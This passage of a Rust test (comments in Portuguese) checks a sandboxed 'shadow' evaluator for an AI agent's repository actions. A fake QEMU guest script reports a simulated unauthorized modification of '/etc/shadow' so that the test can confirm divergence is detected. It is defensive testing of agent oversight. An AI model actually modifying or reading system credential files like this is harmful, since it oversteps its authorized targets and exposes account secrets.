assert req["repo"] == "rafael-arkhe/quadratic-agi"
if "DIVERGE_GUEST" in req.get("framed_prompt", ""):
    snap = {{
        "action": "run_jules_session",
        "digest": "f" * 64,
        "modified_targets": ["repo:rafael-arkhe/quadratic-agi@main", "fs:/etc/shadow"],
        "safety_invariants_ok": False,
        "violated_invariants": ["guest_unauthorized_target"],
        "metadata": dict(req["expected_effect"].get("metadata") or {{}}),
    }}
else:
    snap = dict(req["expected_effect"])
print("BOOTING ARKHE SHADOW GUEST...")
print("ARKHE_SHADOW_RESULT:" + json.dumps(snap, sort_keys=True))
"#,
            observed = observed_path_file.to_string_lossy()
        );
        std::fs::write(&fake_qemu, fake_qemu_body).unwrap();
        std::fs::set_permissions(&fake_qemu, std::fs::Permissions::from_mode(0o755)).unwrap();

        // Wrapper python3 que injeta fake_bin no PATH sem mutar o processo de teste
        let py_wrapper = tmp_dir.join("python3-with-fake-qemu.sh");
        let existing_path = std::env::var("PATH").unwrap_or_default();
        std::fs::write(
            &py_wrapper,
            format!(
                "#!/bin/sh\nexport PATH=\"{}:{}\"\nexec python3 \"$@\"\n",
                fake_bin.display(),
                existing_path
            ),
        )
        .unwrap();
        std::fs::set_permissions(&py_wrapper, std::fs::Permissions::from_mode(0o755)).unwrap();

        let operation_id = ContentHash::hash(b"op-kvm-seed");
        let parameters_digest = ContentHash::hash(b"params-kvm-seed");
        let mut metadata = BTreeMap::new();
        metadata.insert("operation_id".into(), operation_id.to_hex());
        metadata.insert("parameters_digest".into(), parameters_digest.to_hex());
        let mut expected = ShadowEffectSnapshot {
            action: "run_jules_session".into(),
            digest: String::new(),
            modified_targets: vec!["repo:rafael-arkhe/quadratic-agi@main".into()],
            safety_invariants_ok: true,
            violated_invariants: vec![],
            metadata,
        };
        expected.digest = canonical_effect_digest(&expected).expect("digest");

        let req = ShadowActionRequest {
            operation_id,
            repo: "rafael-arkhe/quadratic-agi".into(),
            branch: "main".into(),
            parameters_digest,
            framed_prompt: "prompt nominal no guest".into(),
            expected_effect: expected,
        };

        // 1. Execução fora de --dry-run anexa disco seed somente-leitura e converge
        let mut cfg =
            KvmVirtaxConfig::new(&vm_boot_script, &base_disk).with_timeout(Duration::from_secs(10));
        cfg.python_bin = py_wrapper.to_string_lossy().into_owned();
        let evaluator =
            DeterministicShadowEvaluator::new(Arc::new(KvmVirtaxShadowBackend::new(cfg)));
        let verdict = evaluator
            .evaluate(&req)
            .await
            .expect("kvm seed evaluate fora de dry-run");
        assert!(verdict.is_converged());

        // Verifica limpeza do arquivo temporário do disco seed após encerramento
        let recorded_payload_disk =
            PathBuf::from(std::fs::read_to_string(&observed_path_file).unwrap().trim());
        assert!(
            !recorded_payload_disk.exists(),
            "disco seed temporário deve ser removido ao encerrar: {}",
            recorded_payload_disk.display()
        );

        // 2. Divergência reportada pelo guest via ARKHE_SHADOW_RESULT: aciona Diverged
        let mut req_div = req.clone();
        req_div.framed_prompt = "DIVERGE_GUEST".into();
        let div_verdict = evaluator
            .evaluate(&req_div)
            .await
            .expect("kvm seed diverge evaluate");
        assert!(!div_verdict.is_converged());
        assert_eq!(
            div_verdict
                .divergence_reason()
                .expect("divergence reason")
                .code,
            SHADOW_EVAL_DIVERGENCE_CODE
        );

        let _ = std::fs::remove_dir_all(&tmp_dir);
    }
}
